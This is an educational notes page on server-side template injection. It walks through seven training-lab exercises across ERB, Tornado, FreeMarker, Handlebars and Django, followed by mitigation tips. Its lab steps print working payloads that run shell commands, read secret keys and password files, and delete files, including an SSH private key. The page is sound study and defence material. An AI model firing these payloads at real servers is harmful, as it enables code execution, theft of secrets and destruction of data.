[Home](../README.md) / [All topics](README.md) / Injection

# Server-side template injection (SSTI)

> **In plain words:** Input becomes part of the page's blueprint and runs on the server.

"Hello, Zeeshan!" says the page. It fills your name into a template. But what if your name is `{{7*7}}` and the page says "Hello, 49"? Then the server just did your homework, and it will do much more.

**On this page:** [What it is](#what-it-is) · [Impact](#impact) · [Method](#method) · [Labs](#labs) · [List environment variables (Java)](#list-environment-variables-java) · [Mitigation](#mitigation)

<details>
<summary><b>Jump to a lab (7)</b></summary>

1. [Basic SSTI (ERB, Ruby)](#lab-basic-ssti-erb-ruby)
2. [Code context (Tornado, Python)](#lab-code-context-tornado-python)
3. [Using documentation (FreeMarker, Java)](#lab-using-documentation-freemarker-java)
4. [Unknown language with a known exploit (Handlebars)](#lab-unknown-language-with-a-known-exploit-handlebars)
5. [Information disclosure (Django)](#lab-information-disclosure-django)
6. [Sandboxed environment (FreeMarker)](#lab-sandboxed-environment-freemarker)
7. [Custom exploit](#lab-custom-exploit)

</details>

## What it is

Templates fill pages with data. For example, one template shows "Hello Zeeshan" to one user and "Hello Ali" to another.

- **Safe:** the name is passed to the template as data.
- **Unsafe:** the name is joined into the template itself. An attacker can then enter template code, and the server runs it.

## Impact

- Code runs on the server in many template engines.
- Files, passwords and secret keys are read.
- The attacker may take over the server and reach internal systems.

## Method

1. **Detect:** enter a calculation and look for `49` in the reply. Check both plain text and code contexts:

```text
{{7*7}}
${7*7}
#{7*7}
<%= 7*7 %>
```

2. **Identify:** find the template engine from error messages or by comparing which test works.
3. **Exploit:** use the documentation or a known payload for that engine.

## Labs

In most labs the goal is to delete `/home/carlos/morale.txt`.

### Lab: Basic SSTI (ERB, Ruby)

**Goal:** Delete the file.

**Method:** The `message` in the URL is placed inside the template.

**Steps**

1. Open the first product. The URL contains `message=Unfortunately...`.
2. Change it to `<%= 7*7 %>`, URL-encoded. The page shows `49`.
3. Run a harmless command:

```text
<%= system("id") %>
```

4. Delete the file:

```text
<%= system("rm /home/carlos/morale.txt") %>
```

### Lab: Code context (Tornado, Python)

**Goal:** Delete the file.

**Method:** Your input is already inside `{{ }}`, so close it first and then add your own code.

**Steps**

1. Log in, post a comment and choose a preferred name. The request contains `user.name`.
2. Send that request to Repeater and change the value to:

```text
user.name}}{{7*7}}
```

3. Reload the comment. Your name is followed by `49`.
4. Send an invalid value. The error reveals Tornado.
5. Run a command, then reload the comment:

```text
user.name}}{% import os %}{{os.system('rm /home/carlos/morale.txt')
```

### Lab: Using documentation (FreeMarker, Java)

**Goal:** Delete the file.

**Method:** Find the engine from an error, then look for a dangerous feature in its manual.

**Steps**

1. Edit a product template and add `${foobar}`. The error names FreeMarker.
2. In the documentation, find the `Execute` class, which runs commands.
3. Add this to the template and save:

```text
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("rm /home/carlos/morale.txt") }
```

### Lab: Unknown language with a known exploit (Handlebars)

**Goal:** Delete the file.

**Method:** Identify the engine and use a published payload.

**Steps**

1. Put test characters such as `${{<%[%'"}}%\` in `message`. The error names Handlebars.
2. Search for a Handlebars SSTI payload.
3. Use this one, URL-encoded:

```text
wrtz{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').exec('rm /home/carlos/morale.txt');"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

### Lab: Information disclosure (Django)

**Goal:** Read the framework's secret key.

**Method:** The template can see the `settings` object.

**Steps**

1. Edit a template and add an invalid expression. The error reveals Django.
2. Add `{% debug %}` to list the available objects. `settings` is there.
3. Read the key and submit it:

```text
{{ settings.SECRET_KEY }}
```

### Lab: Sandboxed environment (FreeMarker)

**Goal:** Read `my_password.txt` in the home folder of `carlos`.

**Method:** `Execute` is blocked, but the `product` object still leads to Java's file functions.

**Steps**

1. Edit a template and confirm that you can use `product`.
2. Use this payload:

```text
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/home/carlos/my_password.txt').toURL().openStream().readAllBytes()?join(" ")}
```

3. The reply is a list of numbers. Convert them from ASCII codes to text.
4. Submit the password.

### Lab: Custom exploit

**Goal:** Delete `/home/carlos/.ssh/id_rsa`.

**Method:** The app's own functions can be called from the template. One reads a file, and another deletes it.

**Steps**

1. Upload an invalid avatar. The error reveals `user.setAvatar()` and the file `/home/carlos/User.php`.
2. Change the preferred name value to read that file through your avatar:

```text
user.setAvatar('/home/carlos/User.php','image/png')
```

3. Reload your comment, then open your avatar. It contains the source code.
4. The code shows `gdprDelete()`, which deletes the avatar file.
5. Set the avatar to the target:

```text
user.setAvatar('/home/carlos/.ssh/id_rsa','image/png')
```

6. Reload the comment, change the value to `user.gdprDelete()` and reload it again.

## List environment variables (Java)

```text
${T(java.lang.System).getenv()}
```

## Mitigation

- Use templates without logic where possible.
- Do not let users edit or submit templates.
- Pass user input as data only.

---

Previous: [HTML injection](15-html-injection.md) | Next: [CRLF injection](17-crlf-injection.md)
